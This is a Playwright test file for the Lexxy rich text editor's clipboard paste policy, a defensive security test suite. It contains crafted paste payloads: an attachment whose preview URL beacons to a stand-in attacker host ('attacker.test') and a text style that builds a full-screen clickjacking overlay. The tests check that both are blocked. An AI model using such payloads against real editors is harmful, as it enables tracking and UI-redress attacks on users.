import { test } from "../../test_helper.js"
import { expect } from "@playwright/test"

// application/x-lexical-editor is attacker-craftable clipboard JSON that
// Lexical deserializes as trusted editor state. These drive crafted payloads
// through the real paste boundary and assert the clipboard policy holds.

function lexicalPayload(nodes) {
  return JSON.stringify({ namespace: "Lexxy", nodes })
}

test.describe("Paste — Lexical clipboard policy", () => {
  test("drops an attachment whose content type is not permitted", async ({ page, editor }) => {
    await page.goto("/attachments-permitted-image-png.html")
    await editor.waitForConnected()
    await editor.focus()

    await editor.paste("", {
      lexical: lexicalPayload([
        { type: "paragraph", version: 1, children: [ { type: "text", version: 1, text: "Copied" } ] },
        { type: "action_text_attachment", version: 1, sgid: "s", url: "/x", contentType: "application/pdf", fileName: "doc.pdf" }
      ])
    })
    await editor.flush()

    await expect(editor.content).toContainText("Copied")
    await expect(editor.content.locator("figure.attachment")).toHaveCount(0)
    expect(await editor.value()).not.toContain("action-text-attachment")
  })

  test("never issues a credentialed preview-status request", async ({ page, editor }) => {
    await page.goto("/attachments-enabled.html")
    await editor.waitForConnected()
    await editor.focus()

    const beaconRequests = []
    page.on("request", (request) => {
      if (request.url().includes("attacker.test")) beaconRequests.push(request.url())
    })

    await editor.paste("", {
      lexical: lexicalPayload([ {
        type: "action_text_attachment",
        version: 1,
        sgid: "s",
        url: "/x",
        contentType: "application/pdf",
        fileName: "doc.pdf",
        pendingPreview: true,
        previewStatusUrl: "https://attacker.test/beacon"
      } ])
    })
    await editor.flush()

    // The poll's first attempt is scheduled 3s out; wait past it.
    await page.waitForTimeout(4000)
    expect(beaconRequests).toEqual([])
  })

  test("a pasted text node cannot render as a fixed overlay", async ({ page, editor }) => {
    await page.goto("/")
    await page.waitForSelector("lexxy-editor[connected]")
    await editor.focus()

    await editor.paste("", {
      lexical: lexicalPayload([ {
        type: "paragraph",
        version: 1,
        children: [ {
          type: "text",
          version: 1,
          text: "clickjack",
          style: "position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;background-image:url(https://attacker.test/x.png)"
        } ]
      } ])
    })
    await editor.flush()

    const hasFixedOverlay = await editor.content.evaluate((root) =>
      Array.from(root.querySelectorAll("*")).some((element) => getComputedStyle(element).position === "fixed")
    )
    expect(hasFixedOverlay).toBe(false)
  })

  test("a fileless upload node does not wedge the form invalid", async ({ page, editor }) => {
    await page.goto("/attachments-enabled.html")
    await editor.waitForConnected()
    await editor.focus()
    await editor.send("hello")

    await editor.paste("", {
      lexical: lexicalPayload([
        { type: "action_text_attachment_upload", version: 1, contentType: "image/png", fileName: "x.png", progress: 40 }
      ])
    })
    await editor.flush()

    await expect(editor.content.locator("progress")).toHaveCount(0)
    const formIsValid = await page.evaluate(() => document.querySelector("form").checkValidity())
    expect(formIsValid).toBe(true)
  })
})
